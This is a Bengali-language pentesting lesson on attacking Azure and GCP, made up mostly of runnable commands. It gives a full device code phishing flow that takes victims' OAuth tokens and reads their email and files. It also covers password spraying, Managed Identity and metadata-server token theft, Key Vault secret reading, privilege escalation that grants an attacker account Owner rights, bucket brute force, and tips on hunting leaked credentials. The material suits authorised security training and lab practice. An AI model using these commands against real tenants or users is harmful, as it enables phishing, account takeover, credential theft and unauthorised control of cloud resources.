# ক্লাস ০২: Azure & GCP Pentesting — Entra ID, Storage, Functions, Service Accounts ☁️

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** ক্লাস ০১ (AWS), Cloud basics

---

## 🎯 এই ক্লাসে যা শিখব

- Azure (Microsoft) attack surface
- Entra ID (Azure AD) exploitation
- Device code phishing → OAuth token theft
- Azure Managed Identity abuse
- Azure Storage: Blob, Table, Queue
- GCP attack surface
- GCP IAM & Service Account abuse
- GCP metadata server exploitation
- Multi-cloud attack tools

---

## 🔵 Azure Pentesting

```bash
# ══════════════════════════════════════
# AZURE TOOLS SETUP
# ══════════════════════════════════════
# Azure CLI:
curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash
az login

# PowerZure (Azure exploitation):
git clone https://github.com/hausec/PowerZure
# PowerShell module for Azure pentesting

# ROADtools (Azure AD analysis):
pip3 install roadtools
roadrecon auth -u user@tenant.com -p password
roadrecon gather
roadrecon gui  # web interface at http://localhost:5000

# Stormspotter (Azure graph attack paths):
git clone https://github.com/Azure/Stormspotter
# Visualizes attack paths like BloodHound!

# MicroBurst (Azure security assessment):
git clone https://github.com/NetSPI/MicroBurst
Import-Module ./MicroBurst.psm1

# ══════════════════════════════════════
# AZURE RECON
# ══════════════════════════════════════
# Login:
az login
az account list  # which subscriptions
az account set --subscription SUBSCRIPTION_ID

# Who am I:
az ad signed-in-user show
az account get-access-token

# List all resources:
az resource list --output table
az group list

# List VMs:
az vm list --output table
az vm list-ip-addresses

# List storage accounts:
az storage account list --output table

# List Key Vaults (secrets!):
az keyvault list --output table
az keyvault secret list --vault-name VAULT_NAME
az keyvault secret show --name SECRET --vault-name VAULT

# List App Registrations:
az ad app list --output table

# List Service Principals:
az ad sp list --all --output table

# ══════════════════════════════════════
# ENTRA ID (AZURE AD) ATTACKS
# ══════════════════════════════════════

# User enumeration (no auth needed!):
# Azure allows checking if email exists:
curl "https://login.microsoft.com/common/GetCredentialType" \
    -d '{"Username":"user@target.com"}' \
    -H "Content-Type: application/json"
# "IfExistsResult": 0 = does NOT exist
# "IfExistsResult": 1 = EXISTS!

# Password spraying:
# o365spray:
pip3 install o365spray
o365spray --validate --domain target.com    # validate tenant
o365spray --spray -U users.txt -p 'Winter2024!' --domain target.com

# MSOLSpray (PowerShell):
Invoke-MSOLSpray -UserList users.txt -Password "Winter2024!"

# ══════════════════════════════════════
# DEVICE CODE PHISHING (High-value attack!)
# ══════════════════════════════════════
# Trick victim into authenticating → steal their Azure token!

# Step 1: Generate device code:
curl -X POST https://login.microsoftonline.com/common/oauth2/v2.0/devicecode \
    -d "client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c" \
    -d "scope=https://graph.microsoft.com/.default offline_access"
# Response: user_code (8 chars), device_code, verification_uri

# Step 2: Send victim to: https://microsoft.com/devicelogin
# Victim enters user_code → authenticates → you get their token!

# Step 3: Poll for token:
curl -X POST https://login.microsoftonline.com/common/oauth2/v2.0/token \
    -d "grant_type=urn:ietf:params:oauth:grant-type:device_code" \
    -d "client_id=d3590ed6-52b3-4102-aeff-aad2292ab01c" \
    -d "device_code=DEVICE_CODE_FROM_STEP1"
# When victim authenticates → you get access_token + refresh_token!

# Step 4: Use Graph API with stolen token:
curl https://graph.microsoft.com/v1.0/me \
    -H "Authorization: Bearer ACCESS_TOKEN"
curl https://graph.microsoft.com/v1.0/users \
    -H "Authorization: Bearer ACCESS_TOKEN"
# → Access victim's email, files, Teams messages!

# Tool: TokenTactics (automates device code phishing):
git clone https://github.com/rvrsh3ll/TokenTactics
Import-Module ./TokenTactics.psd1
Get-AzureToken -Client MSTeams  # phish using Teams client ID!

# ══════════════════════════════════════
# AZURE MANAGED IDENTITY ABUSE
# ══════════════════════════════════════
# From inside Azure VM/Container/Function:
# Metadata endpoint (like AWS IMDS):

# Get access token via Managed Identity:
curl "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
    -H "Metadata: true"
# → access_token for Azure Resource Manager!

# Token for different resources:
# Azure Storage:  resource=https://storage.azure.com/
# Key Vault:      resource=https://vault.azure.net
# Graph API:      resource=https://graph.microsoft.com
# Azure SQL:      resource=https://database.windows.net/

# Use the token:
curl https://management.azure.com/subscriptions \
    -H "Authorization: Bearer ACCESS_TOKEN" \
    -H "Content-Type: application/json" \
    "?api-version=2020-01-01"

# ══════════════════════════════════════
# AZURE STORAGE ATTACK
# ══════════════════════════════════════
# Check public blob containers:
curl https://STORAGE_ACCOUNT.blob.core.windows.net/CONTAINER?restype=container&comp=list

# Common container names:
backups, logs, data, uploads, public, media, assets

# With SAS token (found in code/env):
curl "https://STORAGE.blob.core.windows.net/CONTAINER/file.txt?sv=2020-08-04&ss=b&srt=co&sp=r&se=2024-12-31&st=2024-01-01&spr=https&sig=SIGNATURE"

# Azure Storage Explorer (GUI):
# Download: storageexplorer.com
# Enter stolen connection string or SAS URL

# ══════════════════════════════════════
# AZURE PRIVILEGE ESCALATION
# ══════════════════════════════════════
# Add role assignment:
az role assignment create \
    --role "Owner" \
    --assignee ATTACKER_USER_ID \
    --scope /subscriptions/SUBSCRIPTION_ID

# Add user to privileged group:
az ad group member add \
    --group "Global Administrators" \
    --member-id ATTACKER_OBJECT_ID

# Reset another user's password (if Global Admin):
az ad user update --id target@company.com \
    --password 'NewP@ssw0rd!'

# Add credentials to Service Principal:
az ad sp credential reset --id SP_OBJECT_ID
# → Get new secret → authenticate as that service principal
```

---

## 🟢 GCP Pentesting

```bash
# ══════════════════════════════════════
# GCP TOOLS SETUP
# ══════════════════════════════════════
# gcloud CLI:
curl https://sdk.cloud.google.com | bash
gcloud init
gcloud auth login

# GCPBucketBrute (find public GCS buckets):
pip3 install GCPBucketBrute
python3 GCPBucketBrute.py -k wordlist.txt -p target

# GCPTokenReuse:
git clone https://github.com/RedTeamOperations/GCPTokenReuse

# ══════════════════════════════════════
# GCP RECON
# ══════════════════════════════════════
# Who am I:
gcloud auth list
gcloud config list

# List projects:
gcloud projects list

# List instances:
gcloud compute instances list
gcloud compute instances describe INSTANCE --zone ZONE

# List storage buckets:
gsutil ls
gsutil ls gs://BUCKET_NAME  # list contents
gsutil cat gs://BUCKET/file  # read file

# Find public buckets:
# Test: curl https://storage.googleapis.com/BUCKET_NAME/
# Or use GCPBucketBrute

# List service accounts:
gcloud iam service-accounts list

# List IAM bindings:
gcloud projects get-iam-policy PROJECT_ID

# ══════════════════════════════════════
# GCP METADATA SERVER ABUSE
# ══════════════════════════════════════
# From inside GCP VM or via SSRF:
# Metadata: http://metadata.google.internal (or 169.254.169.254)

# Get service account token:
curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
    -H "Metadata-Flavor: Google"
# Response: {"access_token":"ya29...", "expires_in": 3599}

# Use token with Google API:
TOKEN=$(curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
    -H "Metadata-Flavor: Google" | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

curl "https://www.googleapis.com/storage/v1/b?project=PROJECT_ID" \
    -H "Authorization: Bearer $TOKEN"

# List other metadata:
curl "http://metadata.google.internal/computeMetadata/v1/" \
    -H "Metadata-Flavor: Google" --recursive

# SSH keys (if VM has project-level SSH):
curl "http://metadata.google.internal/computeMetadata/v1/project/attributes/ssh-keys" \
    -H "Metadata-Flavor: Google"

# ══════════════════════════════════════
# GCP SERVICE ACCOUNT ABUSE
# ══════════════════════════════════════
# If you have iam.serviceAccountKeys.create:
gcloud iam service-accounts keys create key.json \
    --iam-account=target-sa@PROJECT.iam.gserviceaccount.com
# → key.json = authenticate as that service account!

# Activate service account:
gcloud auth activate-service-account \
    target-sa@PROJECT.iam.gserviceaccount.com \
    --key-file=key.json

# Impersonate service account (without key):
gcloud config set auth/impersonate_service_account SA_EMAIL
gcloud storage buckets list

# ══════════════════════════════════════
# GCP PRIVILEGE ESCALATION
# ══════════════════════════════════════
# Add IAM binding:
gcloud projects add-iam-policy-binding PROJECT_ID \
    --member="user:attacker@gmail.com" \
    --role="roles/owner"

# GCP privesc tool:
git clone https://github.com/RhinoSecurityLabs/GCP-IAM-Privilege-Escalation
python3 PrivEsc.py
# Shows all possible privilege escalation paths!
```

---

## 🎯 Multi-Cloud Tools

```bash
# ══════════════════════════════════════
# CLOUDBRUTE (find cloud resources)
# ══════════════════════════════════════
go install github.com/0xsha/CloudBrute@latest
cloudbrute -d target.com -k wordlist.txt -t 80

# ══════════════════════════════════════
# CLOUD_ENUM (bucket/resource brute force)
# ══════════════════════════════════════
pip3 install cloud-enum
cloud-enum -k target-company -k targetcompany -k target_company

# ══════════════════════════════════════
# SCARECROW (cloud IAM visualizer)
# ══════════════════════════════════════
# Visualize cross-cloud privilege paths

# ══════════════════════════════════════
# TRIVY (cloud misconfiguration scanner)
# ══════════════════════════════════════
curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh | sh
trivy config ./terraform-files/       # scan IaC configs
trivy config ./cloudformation.yaml
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Device code phishing is very effective
# User doesn't need to enter password on attacker-controlled site
# They go to legitimate Microsoft site → confused → enters code
# 80%+ success rate in social engineering!

# Tip 2: Azure Storage SAS tokens expire but are often reused
# Search code repos for SAS tokens → try them!

# Tip 3: GCP default service accounts are powerful
# Compute Engine default SA often has Editor access!
# IMDS gives it freely to any code on the VM

# Tip 4: Cross-cloud lateral movement
# AWS → AssumeRole → access Azure resources via federation
# Find cross-cloud trust relationships!

# Tip 5: CloudGoat (AWS) + PurpleCloud (Azure) for practice
pip3 install cloudgoat
git clone https://github.com/iknowjason/PurpleCloud
# Vulnerable-by-design cloud labs!

# Tip 6: Hunt for exposed credentials in:
# GitHub, GitLab, Pastebin, Dockerhub images
# npm packages (often have cloud creds in source)
# Mobile apps (decompile → find hardcoded credentials)
```

---

## ✅ চেকলিস্ট

- [ ] Azure CLI দিয়ে login করেছি ও resources list করেছি
- [ ] ROADtools দিয়ে Entra ID enumerate করেছি
- [ ] Device code phishing flow বুঝেছি ও lab-এ test করেছি
- [ ] Azure Managed Identity token extract করেছি
- [ ] Public Azure Blob container খুঁজে পেয়েছি
- [ ] GCP metadata server থেকে service account token পেয়েছি
- [ ] GCPBucketBrute দিয়ে public buckets খুঁজেছি
- [ ] Cloud-enum দিয়ে multi-cloud resource enumeration করেছি
- [ ] CloudGoat ও PurpleCloud lab setup করেছি
